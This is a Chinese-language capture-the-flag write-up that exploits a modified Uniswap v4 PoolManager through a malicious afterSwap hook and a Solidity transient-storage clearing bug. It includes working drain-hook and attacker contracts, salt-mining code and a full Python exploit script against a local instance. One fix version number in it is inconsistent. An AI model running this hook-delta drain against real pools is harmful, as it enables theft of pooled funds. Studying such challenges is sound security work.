# Needy Admin Overdose

主要漏洞为 solidity 在 2026 年被发现的一个高严重度的已知漏洞，在 0.3.34 版本中被修复，可以在这里找到 [TransientStorageClearingHelperCollision](https://docs.soliditylang.org/en/latest/bugs.html)。这个题目本来另一个漏洞的，试了一下发现被 ds 十分钟不到解决了，因此换成了现在这个，但 zk 里涉及的值算都算了就保留了下来。

#### 1. 先看附件和游戏入口

一个实例，完整合约源码、reward 电路和 `foundry.toml`。从源码目录能先认出几组关键组件：全局 singleton `PoolManager`、house 池的 `HouseHook`、负责注入流动性的 `HouseLiquidity`、管理四个阶段的 `GameV4`、玩家买卖用的 `PlayerBot`，以及收取 0.5 WETH 的 `FlagVault`。官方 v4-core 的源码也在同一目录里，因此后续可以把它和官方实现直接对照。

`/config.json` 里面有 `game`、`poolManager`、`playerBot`、`token`、`weth`、`flagVault`、`initialTick`、池费率、玩家地址和玩家私钥。题目目标是持有 `FlagNFT`，然后用玩家地址对 `/nonce` 给出的消息签名。此时能确定的只有两件事：最终需要 0.5 WETH，正常操作入口是 `PlayerBot` 和 house 池。

#### 2. 走正常流程

游戏阶段是 `Setup -> Production -> Trading -> Settlement`。先在 Setup 选择词条，Production 提交 reward proof 领取产物，Trading 把产物卖进 WETH/ProductToken 池，最后在 Settlement 调用 `settle()`。词条表只有 7 位，把电路、配方和词条约束一起检查后，`0x6F` 是产出最高的可行组合，奖励点数为 30000，产量为：

```text
1000 * (10000 + 30000) / 10000 = 4000 token
```

为了判断“最高产量全卖”是否足够，直接按池子的初始状态计算。实例配置给的是 `initialTick = 92103`，house 池全范围流动性为 `L = 1e22`。WETH 是 currency0、ProductToken 是 currency1，因此当前价格为：

```text
sqrtP = sqrt(1.0001 ^ 92103) = 99.97496032157664
```

全范围流动性对应的两种储备约为：

```text
WETH reserve   = L / sqrtP = 100.02504594984866332877 WETH
token reserve  = L * sqrtP = 999749.60321576636853337 token
```

卖出全部 4000 枚时，先扣 0.3% 手续费：

```text
amountInWithFee = 4000 * 997 / 1000 = 3988 token
```

恒定乘积池的 WETH 输出为：

```text
out = reserveWETH * amountInWithFee / (reserveToken + amountInWithFee)
    = 100.02504594984866332877 * 3988
      / (999749.60321576636853337 + 3988)
    = 0.39741450551419441511 WETH
```

这个结果仍然小于 flag 的 0.5 WETH。house bots 虽然还能推一下价格，但每步交易量相对池子深度很小，而且最多只能走两步，无法补上约 0.1026 WETH 的缺口。正常经营到这里就撞墙了，继续调整产线没有意义，只能回去审计合约。

~~当然，考虑到都 week4 了，肯定不可能前端玩玩游戏就可以过的。~~

#### 3. 从官方 v4 的 hook delta 开始

先读游戏合约，奖励层并没有留下明显缺口。`GameV4.produce()` 同时要求 `firstMods == lastMods == selectedMods`，proof 绑定 `selectedMods` 和 `playerId`，`claimedBps` 又只补差额，所以重复提交、切换词条或循环阶段都不能多铸。于是把注意力转到 `PoolManager` 与官方 v4-core 不同的部分。

`PoolManager.swap()` 拿到 `afterSwap` 的返回值后会先记 hook 的账，再记 swapper 的账：

```solidity
BalanceDelta hookDelta;
(swapDelta, hookDelta) = key.hooks.afterSwap(key, params, swapDelta, hookData, beforeSwapDelta);

if (hookDelta != BalanceDeltaLibrary.ZERO_DELTA) {
    _accountPoolBalanceDelta(key, hookDelta, address(key.hooks));
}

_accountPoolBalanceDelta(key, swapDelta, msg.sender);
```

`Hooks.afterSwap()` 内部还会执行 `swapDelta = swapDelta - hookDelta`。如果恶意 hook 在 `afterSwap` 里 `manager.take(WETH, hook, 10e18)`，再返回等额的 `+10e18`，它自己的 `take` 是负 delta、返回值是正 delta，hook 净额归零；与此同时，swap caller 的 delta 被减去 10 WETH，等于 caller 欠了这笔钱。

为了确认这个现象能不能直接拿钱，先构造一个最小 hook 做验证：在同一笔 `unlock()` 里加流动性、swap、把 caller 的债务正常 settle，再取回 swap 输出。结果攻击者只赚到约 0.000996 WETH，singleton 也只少了同样的一点点。hook 单独不能凭空拿走 10 WETH，它只是把成本转嫁给 swap 的调用者，所以还需要另一个能让 caller 债务不进入账本的条件。

#### 4. 找到没有清干净的 `settleNonce`

继续对照 `PoolManager` 的补丁，发现合约只增加了一个持久化 `uint256 settleNonce`，而且它紧跟在两个 transient 变量后面：

```solidity
bool transient internal accountingSkip;
uint256 transient internal settleLatch;
uint256 internal settleNonce;
```

每笔 `unlock()` 在回调结束、检查 `NonzeroDeltaCount` 之后执行：

```solidity
settleLatch = 1;
delete settleLatch;
settleNonce = 1;
delete settleNonce;
```

附件里的 `foundry.toml` 正好使用 `solc 0.8.28`、`optimizer_runs = 200` 和 `via_ir = true`，这段连续清理会触发已知的 transient storage clearing helper collision。因此 `delete settleLatch` 和 `delete settleNonce` 被编译成同一条清理路径，transient 的 latch 被清除后，持久化的 `settleNonce` 没有被清掉，最终仍为 1。

直接读实例的 `settleNonceValue()`，返回值已经是 1，说明在开始攻击前已经有 unlock 执行过，残留状态实际存在。接下来检查它会影响哪一段记账：

```bash
GATE=http://127.0.0.1:8080
POOL_MANAGER=$(curl -s "$GATE/config.json" | jq -r .poolManager)
cast call "$POOL_MANAGER" 'settleNonceValue()(uint256)' --rpc-url "$GATE/rpc"
```

`swap()` 里的 skip 条件本来已经收窄为 stale nonce 且 hook 产生了非零 delta：

```solidity
bool hookMoved = hookDelta != BalanceDeltaLibrary.ZERO_DELTA
    || BeforeSwapDelta.unwrap(beforeSwapDelta) != 0;

accountingSkip = settleNonce != 0 && hookMoved;
_accountPoolBalanceDelta(key, swapDelta, msg.sender);
accountingSkip = false;
```

`_accountDelta()` 在 `accountingSkip` 为真时直接返回。也就是说，本笔 swap 的 caller 债务不会进入 `currencyDelta`，`NonzeroDeltaCount` 仍然为零，`unlock()` 收尾时不会回滚。但 skip 条件同时要求 `hookMoved`，所以普通的免费 LP、无 hook 的免费 swap 仍然会被正常计数；只有带非零 hook delta 的恶意 swap 才走得通。

到这里两段逻辑已经能接起来：hook 先在 `afterSwap` 里把 10 WETH 从 singleton 转给玩家，并返回等额 delta；`Hooks.afterSwap()` 因此让 swap caller 欠下 10 WETH；随后 `settleNonce` 的残留把 caller 这段债务跳过。hook 自己的净 delta 为零，`NonzeroDeltaCount` 也回到零，而 singleton 已经少了 10 WETH。

#### 5. 构造恶意池和攻击顺序

恶意 hook 需要 `beforeSwap` 和 `afterSwap` 的权限，同时两者都要能返回 delta。Uniswap v4 从地址低 14 位判断 hook 权限，因此目标地址必须满足：

```text
BEFORE_SWAP                0x80
BEFORE_SWAP_RETURNS_DELTA  0x08
AFTER_SWAP                 0x40
AFTER_SWAP_RETURNS_DELTA   0x04
------------------------------
                           0xCC
```

最终 hook 只需要额外把 `DRAIN` 固定为 10 WETH，并把接收者改成玩家：

```solidity
contract DrainHookV4 is IHooks {
    IPoolManager public immutable manager;
    address public immutable player;
    Currency public immutable weth;
    uint256 public constant DRAIN = 10e18;

    function afterSwap(address, PoolKey calldata, SwapParams calldata, BalanceDelta, bytes calldata)
        external returns (bytes4, int128)
    {
        manager.take(weth, address(this), DRAIN);
        IERC20Minimal(Currency.unwrap(weth)).transfer(player, DRAIN);
        return (IHooks.afterSwap.selector, int128(uint128(DRAIN)));
    }
}
```

直接用普通 CREATE 部署很难控制地址，所以用实例附件的 `Create2Deployer` 枚举 salt，直到预测地址的低 14 位为 `0xCC`。攻击合约初始化自己的 `WETH/ProductToken` 池，费率和初始 tick 从 `/config.json` 读取，然后连续执行两笔 unlock：第一笔加入全范围流动性并正常 settle 两个币种；第二笔只做 token 到 WETH 的 swap，不支付 caller 债务。

搜索 salt 和预测地址用 `eth_hash.auto.keccak` 即可：

```python
from eth_hash.auto import keccak


def mine_hook_salt(deployer, init_code):
    init_hash = keccak(init_code)
    prefix = b"\xff" + bytes.fromhex(deployer[2:])
    for salt in range(1_000_000):
        salt_bytes = salt.to_bytes(32, "big")
        address = keccak(prefix + salt_bytes + init_hash)[12:]
        if int.from_bytes(address, "big") & 0x3FFF == 0xCC:
            return salt_bytes, "0x" + address.hex()
    raise RuntimeError("hook salt not found")
```

攻击合约的账户操作集中在两笔 unlock：

```solidity
contract V4Attacker is IUnlockCallback {
    function attack() external {
        manager.unlock(abi.encode(uint8(0)));
        manager.unlock(abi.encode(uint8(1)));
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        require(msg.sender == address(manager), "not manager");
        uint8 kind = abi.decode(data, (uint8));

        if (kind == 0) {
            (BalanceDelta delta,) = manager.modifyLiquidity(
                key,
                ModifyLiquidityParams(-887220, 887220, 1e18, bytes32(0)),
                ""
            );
            settle(key.currency0, negative(delta.amount0()));
            settle(key.currency1, negative(delta.amount1()));
        } else {
            uint160 limit = tokenIs0
                ? TickMath.MIN_SQRT_PRICE + 1
                : TickMath.MAX_SQRT_PRICE - 1;
            manager.swap(
                key,
                SwapParams(tokenIs0, -int256(1e15), limit),
                ""
            );
        }
        return "";
    }
}
```

攻击池需要约 100 枚 token 和 0.01 WETH 作为全范围流动性，所以不能把 4000 枚全部卖光，实际留下 110 枚 token，并再转入 0.02 WETH。这样从 house 池卖出的是 3890 枚。按同一组储备计算：

```text
amountInWithFee = 3890 * 997 / 1000 = 3878.33 token

out = 100.02504594984866332877 * 3878.33
      / (999749.60321576636853337 + 3878.33)
    = 0.38652783927176412918 WETH
```

链上整数计算向下取整，实际到账为 `386527839271764128` wei。

第二笔 swap 触发恶意 hook 的 `afterSwap`，hook 从 singleton `take(10e18 WETH)`，立即转给玩家，再返回等额 delta。随后 `settleNonce` 的残留让 caller 的 10 WETH 债务被跳过，两笔 unlock 都能正常结束。玩家原本已有诚实卖出的约 0.3865 WETH，再从 singleton 抽到 10 WETH，足以支付 `FlagVault` 的 0.5 WETH。

#### 6. Exp

```python
from __future__ import annotations

import json
import os
import shutil
import subprocess
import tempfile
import time
import urllib.request
from decimal import Decimal, getcontext
from pathlib import Path

from eth_abi.abi import decode as abi_decode
from eth_abi.abi import encode as abi_encode
from eth_account import Account
from eth_account.messages import encode_defunct
from eth_account.signers.local import LocalAccount
from eth_hash.auto import keccak
from eth_utils.address import to_checksum_address

GATE = os.environ.get("GATE", "http://127.0.0.1:8080").rstrip("/")
RPC = GATE + "/rpc"
HERE = Path(__file__).resolve().parent
ROOT = Path(os.environ.get("ATTACHMENT_ROOT", HERE / "attachments")).resolve()

MODS = 0x6F
HOOK_BITS = 0xCC
TOKEN_RESERVE = 110 * 10**18
ATTACK_WETH = 2 * 10**16
# 0x6F 对应的一组可行链路倍率。
PLAN_6F = [
    0, 0, 0, 0, 0, 0, 0, 0, 1, 0, 0, 0, 0, 0, 0, 1, 1, 0, 0, 0, 0, 1,
    0, 0, 0, 0, 0, 0, 0, 2, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0,
    0, 0, 0, 0, 0, 0, 0, 0, 0,
]

ATTACK_SOURCE_PATH = HERE / "V4Attack.sol"


def get_json(path: str) -> dict:
    """读取实例 JSON 接口。"""
    with urllib.request.urlopen(GATE + path, timeout=30) as response:
        return json.load(response)


def get_bytes(path: str) -> bytes:
    """读取 proof 所需的 wasm/zkey。"""
    with urllib.request.urlopen(GATE + path, timeout=120) as response:
        return response.read()


def post_json(path: str, payload: dict) -> dict:
    request = urllib.request.Request(
        GATE + path,
        json.dumps(payload).encode(),
        {"content-type": "application/json"},
    )
    with urllib.request.urlopen(request, timeout=30) as response:
        return json.load(response)


def rpc(method: str, params: list):
    """发送 JSON-RPC 请求。"""
    request = urllib.request.Request(
        RPC,
        json.dumps({"jsonrpc": "2.0", "id": 1, "method": method, "params": params}).encode(),
        {"content-type": "application/json"},
    )
    with urllib.request.urlopen(request, timeout=30) as response:
        payload = json.load(response)
    return payload.get("result")


def encode_call(signature: str, types=(), args=()):
    return keccak(signature.encode())[:4] + abi_encode(list(types), list(args))


def call_contract(to: str, signature: str, types=(), args=(), output_types=()):
    data = encode_call(signature, types, args)
    raw = rpc("eth_call", [{"to": to, "data": "0x" + data.hex()}, "latest"])
    if not output_types:
        return raw
    return abi_decode(list(output_types), bytes.fromhex(raw[2:]))


def balance(token: str, owner: str) -> int:
    return call_contract(
        token, "balanceOf(address)", ["address"], [owner], ["uint256"]
    )[0]


def wait_receipt(tx_hash: str) -> dict:
    while True:
        receipt = rpc("eth_getTransactionReceipt", [tx_hash])
        if receipt is not None:
            return receipt
        time.sleep(0.1)


def send(to: str | None, data: bytes, account: LocalAccount, value: int = 0) -> dict:
    """签名并发送一笔 legacy 交易。"""
    unsigned = {
        "value": value,
        "data": "0x" + data.hex(),
        "nonce": int(rpc("eth_getTransactionCount", [account.address, "pending"]), 16),
        "gasPrice": int(rpc("eth_gasPrice", []), 16),
        "chainId": int(rpc("eth_chainId", []), 16),
    }
    estimate = {"from": account.address, "value": hex(value), "data": unsigned["data"]}
    if to is not None:
        to = to_checksum_address(to)
        unsigned["to"] = to
        estimate["to"] = to
    unsigned["gas"] = int(rpc("eth_estimateGas", [estimate]), 16) * 13 // 10
    signed = account.sign_transaction(unsigned)
    raw = signed.raw_transaction
    if isinstance(raw, bytes):
        raw = "0x" + raw.hex()
    return wait_receipt(rpc("eth_sendRawTransaction", [raw]))


def send_call(
    to: str,
    signature: str,
    account: LocalAccount,
    types=(),
    args=(),
) -> dict:
    return send(to, encode_call(signature, types, args), account)


def artifact(relative: str) -> dict:
    path = ROOT / "out" / f"{relative}.json"
    return json.loads(path.read_text(encoding="utf-8"))


def deploy(relative: str, account: LocalAccount, types=(), args=()) -> str:
    """从 Foundry artifact 部署合约。"""
    info = artifact(relative)
    code = bytes.fromhex(info["bytecode"]["object"][2:])
    if types:
        code += abi_encode(list(types), list(args))
    return send(None, code, account)["contractAddress"]


def sqrt_price_x96(tick: int) -> int:
    getcontext().prec = 120
    root = (Decimal("1.0001") ** tick).sqrt()
    return int(root * (Decimal(2) ** 96))


def mine_hook_salt(deployer: str, init_code: bytes) -> tuple[bytes, str]:
    """搜索 hook 地址所需的 CREATE2 salt。"""
    init_hash = keccak(init_code)
    prefix = b"\xff" + bytes.fromhex(deployer[2:])
    salt = 0
    while True:
        salt_bytes = salt.to_bytes(32, "big")
        address = keccak(prefix + salt_bytes + init_hash)[12:]
        if int.from_bytes(address, "big") & 0x3FFF == HOOK_BITS:
            return salt_bytes, "0x" + address.hex()
        salt += 1


def snarkjs_command() -> list[str]:
    if os.environ.get("SNARKJS"):
        return [os.environ["SNARKJS"]]
    found = shutil.which("snarkjs")
    if found:
        return [found]
    return ["npx", "--yes", "snarkjs"]


def run_snark(*args: str) -> str:
    process = subprocess.run(
        [*snarkjs_command(), *args],
        capture_output=True,
        text=True,
        check=True,
    )
    return process.stdout.strip()


def reward_proof(player_id: int):
    """使用实例的 wasm/zkey 生成 reward proof。"""
    with tempfile.TemporaryDirectory() as temp:
        directory = Path(temp)
        wasm = directory / "reward.wasm"
        zkey = directory / "reward_final.zkey"
        input_path = directory / "input.json"
        proof_path = directory / "proof.json"
        public_path = directory / "public.json"

        wasm.write_bytes(get_bytes("/zk/reward.wasm"))
        zkey.write_bytes(get_bytes("/zk/reward_final.zkey"))
        input_path.write_text(
            json.dumps({
                "l": [str(value) for value in PLAN_6F],
                "mods": str(MODS),
                "playerId": str(player_id),
            }),
            encoding="utf-8",
        )

        run_snark(
            "groth16", "fullprove",
            str(input_path), str(wasm), str(zkey),
            str(proof_path), str(public_path),
        )
        calldata = run_snark(
            "zkey", "export", "soliditycalldata",
            str(public_path), str(proof_path),
        )

    a, b, c, signals = json.loads("[" + calldata + "]")
    return (
        [int(value, 0) for value in a],
        [[int(value, 0) for value in row] for row in b],
        [int(value, 0) for value in c],
        [int(value, 0) for value in signals],
    )


def build_payload(mods: int, player_id: int, cycle: int) -> bytes:
    """构造 produce() 使用的 NX 载荷。"""
    header = (
        b"NX"
        + bytes([3, 1, 0, 3, 0, 0])
        + int(player_id).to_bytes(8, "big")
        + int(cycle).to_bytes(4, "little")
        + int(mods).to_bytes(4, "big")
    )
    mods_tlv = bytes([0x01, 1, mods])
    settle_tlv = bytes([0x02, 1, 0])
    pad_len = 24
    pad = bytes([0x04, pad_len]) + bytes(pad_len)
    body = header + mods_tlv + settle_tlv + pad
    return body + keccak(body)[:4]


def main() -> None:
    # 读取配置并构造玩家账户。
    config = get_json("/config.json")
    private_key = os.environ.get("PLAYER_PRIVATE_KEY") or config["playerPrivateKey"]
    account: LocalAccount = Account().from_key(private_key)

    def tx(to, signature, types=(), args=()):
        return send_call(to, signature, account, types, args)

    def deploy_tx(relative, types=(), args=()):
        return deploy(relative, account, types, args)

    player = config["playerAddress"]
    player_id = int(config["playerId"])
    token = config["token"]
    weth = config["weth"]
    manager = config["poolManager"]
    game = config["game"]
    driver = config["phaseDriver"]
    bot = config["playerBot"]
    vault = config["flagVault"]
    flag_price = int(config["flagPrice"])
    initial_tick = int(config["initialTick"])
    print("玩家地址:", player)
    print("PoolManager:", manager)

    # 进入生产阶段并提交 reward proof。
    tx(game, "setMods(uint8)", ["uint8"], [MODS])
    tx(driver, "advance()")
    cycle = call_contract(game, "cycleId()", output_types=["uint64"])[0]

    print("正在生成 reward proof")
    a, b, c, signals = reward_proof(player_id)
    payload = build_payload(MODS, player_id, cycle)
    tx(
        game,
        "produce(bytes,uint256[2],uint256[2][2],uint256[2],uint256[8])",
        ["bytes", "uint256[2]", "uint256[2][2]", "uint256[2]", "uint256[8]"],
        [payload, a, b, c, signals],
    )
    tx(driver, "advance()")

    # 卖出大部分产物，为恶意池准备 token 和 WETH。
    minted = balance(token, player)
    sell_amount = minted - TOKEN_RESERVE
    print("已铸造产物:", minted)
    print("准备卖出:", sell_amount)

    tx(
        token, "approve(address,uint256)",
        ["address", "uint256"], [bot, sell_amount],
    )
    tx(
        bot, "deposit(address,uint256)",
        ["address", "uint256"], [token, sell_amount],
    )
    tx(
        bot, "sell(uint256,uint256)",
        ["uint256", "uint256"], [sell_amount, 0],
    )
    tx(bot, "withdraw(address)", ["address"], [weth])
    print("卖出后 WETH:", balance(weth, player))

    # 将攻击合约放入附件工程并编译。
    print("正在编译攻击合约")
    attack_dir = ROOT / "contract" / "src" / "solve"
    attack_dir.mkdir(parents=True, exist_ok=True)
    shutil.copyfile(ATTACK_SOURCE_PATH, attack_dir / "V4Attack.sol")

    subprocess.run(
        ["forge", "build", "--offline"],
        cwd=ROOT,
        capture_output=True,
        text=True,
        check=True,
    )

    drain_info = artifact("V4Attack.sol/DrainHookV4")
    hook_init = (
        bytes.fromhex(drain_info["bytecode"]["object"][2:])
        + abi_encode(["address", "address", "address"], [manager, player, weth])
    )

    # 部署 Create2Deployer，并挖出低 14 位为 0xCC 的 hook。
    create2 = deploy_tx(
        "Create2Deployer.sol/Create2Deployer",
    )
    salt, hook = mine_hook_salt(create2, hook_init)
    print("恶意 hook 地址:", hook)
    tx(
        create2, "deploy(bytes,bytes32)",
        ["bytes", "bytes32"], [hook_init, salt],
    )

    # 部署攻击合约。
    attacker = deploy_tx(
        "V4Attack.sol/V4Attacker",
        ["address", "address", "address", "address", "uint160", "address"],
        [
            manager, player, token, weth,
            sqrt_price_x96(initial_tick),
            hook,
        ],
    )
    print("攻击合约地址:", attacker)

    tx(
        token, "transfer(address,uint256)",
        ["address", "uint256"], [attacker, TOKEN_RESERVE],
    )
    tx(
        weth, "transfer(address,uint256)",
        ["address", "uint256"], [attacker, ATTACK_WETH],
    )

    # 发起攻击并计算本次 WETH 增量。
    before = balance(weth, player)
    tx(attacker, "attack()")
    after = balance(weth, player)
    drained = after - before
    print("本次抽取 WETH:", drained)

    # 使用获得的 WETH 购买 FlagNFT。
    tx(
        weth, "approve(address,uint256)",
        ["address", "uint256"], [vault, flag_price],
    )
    tx(vault, "buyFlag()")
    print("已购买 FlagNFT")
    tx(driver, "advance()")
    tx(game, "settle()")
    profit = call_contract(game, "profitWeth()", output_types=["uint256"])[0]
    print("记录利润:", profit)

    # 对 nonce message 签名并领取 flag。
    print("正在请求 flag")
    nonce = get_json("/nonce")
    signature = account.sign_message(encode_defunct(text=nonce["message"])).signature
    if isinstance(signature, bytes):
        signature = "0x" + signature.hex()
    elif not signature.startswith("0x"):
        signature = "0x" + signature

    result = post_json(
        "/flag",
        {
            "playerId": player_id,
            "nonce": nonce["nonce"],
            "signature": signature,
        },
    )
    print(json.dumps(result, ensure_ascii=False, indent=2))


if __name__ == "__main__":
    main()

```
